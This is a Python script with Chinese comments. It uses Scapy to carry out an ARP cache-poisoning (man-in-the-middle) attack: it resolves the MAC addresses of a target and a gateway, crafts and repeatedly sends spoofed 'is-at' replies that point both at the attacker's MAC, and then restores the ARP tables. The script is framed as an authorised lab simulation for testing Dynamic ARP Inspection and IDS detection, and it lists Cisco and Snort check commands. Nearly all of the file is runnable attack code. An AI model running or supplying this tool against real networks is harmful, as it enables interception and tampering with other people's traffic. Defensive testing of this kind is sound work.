#!/usr/bin/env python3
"""
ARP 欺骗攻击模拟代理 — 仅限授权测试使用
在受控实验室环境中使用 Scapy 模拟 ARP 欺骗攻击，
以测试网络检测能力并验证 DAI 对策。

警告：仅在隔离测试网络上，持有明确书面授权时使用。
"""

import json
import sys
import time
from datetime import datetime, timezone

from scapy.all import ARP, Ether, sendp, srp, conf, get_if_list, get_if_hwaddr


def get_mac(ip: str, iface: str) -> str:
    """通过 ARP 请求解析给定 IP 的 MAC 地址。"""
    ans, _ = srp(
        Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst=ip),
        timeout=3, verbose=False, iface=iface,
    )
    if ans:
        return ans[0][1].hwsrc
    return None


def scan_network(network_cidr: str, iface: str) -> list[dict]:
    """扫描本地网络段以发现活跃主机。"""
    ans, _ = srp(
        Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst=network_cidr),
        timeout=5, verbose=False, iface=iface,
    )
    hosts = []
    for sent, received in ans:
        hosts.append({
            "ip": received.psrc,
            "mac": received.hwsrc,
            "responded": True,
        })
    return hosts


def craft_arp_poison_packets(
    target_ip: str, target_mac: str,
    gateway_ip: str, gateway_mac: str,
    attacker_mac: str,
) -> tuple:
    """为目标和网关构造 ARP 投毒数据包。"""
    target_packet = Ether(dst=target_mac) / ARP(
        op="is-at",
        psrc=gateway_ip,
        hwsrc=attacker_mac,
        pdst=target_ip,
        hwdst=target_mac,
    )

    gateway_packet = Ether(dst=gateway_mac) / ARP(
        op="is-at",
        psrc=target_ip,
        hwsrc=attacker_mac,
        pdst=gateway_ip,
        hwdst=gateway_mac,
    )

    return target_packet, gateway_packet


def send_arp_poison(
    target_pkt, gateway_pkt, iface: str, count: int = 5, interval: float = 2.0
) -> dict:
    """发送 ARP 投毒数据包并记录活动。"""
    results = {"packets_sent": 0, "start_time": "", "end_time": ""}
    results["start_time"] = datetime.now(timezone.utc).isoformat()

    for i in range(count):
        sendp(target_pkt, iface=iface, verbose=False)
        sendp(gateway_pkt, iface=iface, verbose=False)
        results["packets_sent"] += 2
        if i < count - 1:
            time.sleep(interval)

    results["end_time"] = datetime.now(timezone.utc).isoformat()
    return results


def restore_arp(
    target_ip: str, target_mac: str,
    gateway_ip: str, gateway_mac: str,
    iface: str,
) -> None:
    """恢复合法 ARP 条目以撤销欺骗。"""
    restore_target = Ether(dst=target_mac) / ARP(
        op="is-at",
        psrc=gateway_ip,
        hwsrc=gateway_mac,
        pdst=target_ip,
        hwdst=target_mac,
    )
    restore_gateway = Ether(dst=gateway_mac) / ARP(
        op="is-at",
        psrc=target_ip,
        hwsrc=target_mac,
        pdst=gateway_ip,
        hwdst=gateway_mac,
    )

    for _ in range(5):
        sendp(restore_target, iface=iface, verbose=False)
        sendp(restore_gateway, iface=iface, verbose=False)
        time.sleep(0.5)


def verify_detection(expected_alerts: list[str]) -> dict:
    """验证安全控制措施是否检测到了 ARP 欺骗尝试。"""
    return {
        "expected_detections": expected_alerts,
        "note": "检查 IDS/IPS 告警、SIEM 事件和交换机 DAI 日志中的 ARP 异常检测",
        "check_commands": [
            "show ip arp inspection statistics  # Cisco 交换机 DAI",
            "show ip arp inspection log  # DAI 违规日志",
            "grep 'arp' /var/log/snort/alert  # Snort ARP 告警",
        ],
    }


def generate_report(
    hosts: list, target_ip: str, gateway_ip: str,
    send_results: dict, detection: dict,
) -> str:
    """生成 ARP 欺骗模拟报告。"""
    lines = [
        "ARP 欺骗攻击模拟报告 — 仅限授权测试使用",
        "=" * 65,
        f"日期：{datetime.now(timezone.utc).strftime('%Y-%m-%d %H:%M UTC')}",
        "",
        f"发现的网络主机数：{len(hosts)}",
        f"目标：{target_ip}",
        f"网关：{gateway_ip}",
        "",
        "模拟结果：",
        f"  已发送数据包：{send_results['packets_sent']}",
        f"  开始时间：{send_results['start_time']}",
        f"  结束时间：{send_results['end_time']}",
        "",
        "检测验证：",
    ]
    for cmd in detection["check_commands"]:
        lines.append(f"  $ {cmd}")

    return "\n".join(lines)


if __name__ == "__main__":
    print("[!] ARP 欺骗模拟 — 仅限授权测试使用")
    print("[!] 继续操作前请确保您持有书面授权。\n")

    if len(sys.argv) < 4:
        print(f"用法：{sys.argv[0]} <target_ip> <gateway_ip> <interface>")
        print(f"  示例：{sys.argv[0]} 192.168.1.100 192.168.1.1 eth0")
        sys.exit(1)

    target_ip = sys.argv[1]
    gateway_ip = sys.argv[2]
    iface = sys.argv[3]
    count = int(sys.argv[4]) if len(sys.argv) > 4 else 5

    print(f"[*] 正在解析 {iface} 上的 MAC 地址...")
    target_mac = get_mac(target_ip, iface)
    gateway_mac = get_mac(gateway_ip, iface)
    attacker_mac = get_if_hwaddr(iface)

    if not target_mac or not gateway_mac:
        print("[!] 无法解析 MAC 地址。请确保主机可达。")
        sys.exit(1)

    print(f"[*] 目标：{target_ip}（{target_mac}）")
    print(f"[*] 网关：{gateway_ip}（{gateway_mac}）")
    print(f"[*] 攻击者：{attacker_mac}")

    target_pkt, gw_pkt = craft_arp_poison_packets(
        target_ip, target_mac, gateway_ip, gateway_mac, attacker_mac
    )

    print(f"[*] 正在发送 {count} 轮 ARP 投毒...")
    results = send_arp_poison(target_pkt, gw_pkt, iface, count=count)

    print("[*] 正在恢复 ARP 表...")
    restore_arp(target_ip, target_mac, gateway_ip, gateway_mac, iface)

    detection = verify_detection(["DAI 违规", "ARP 异常 IDS 告警", "SIEM ARP 事件"])
    report = generate_report([], target_ip, gateway_ip, results, detection)
    print(report)
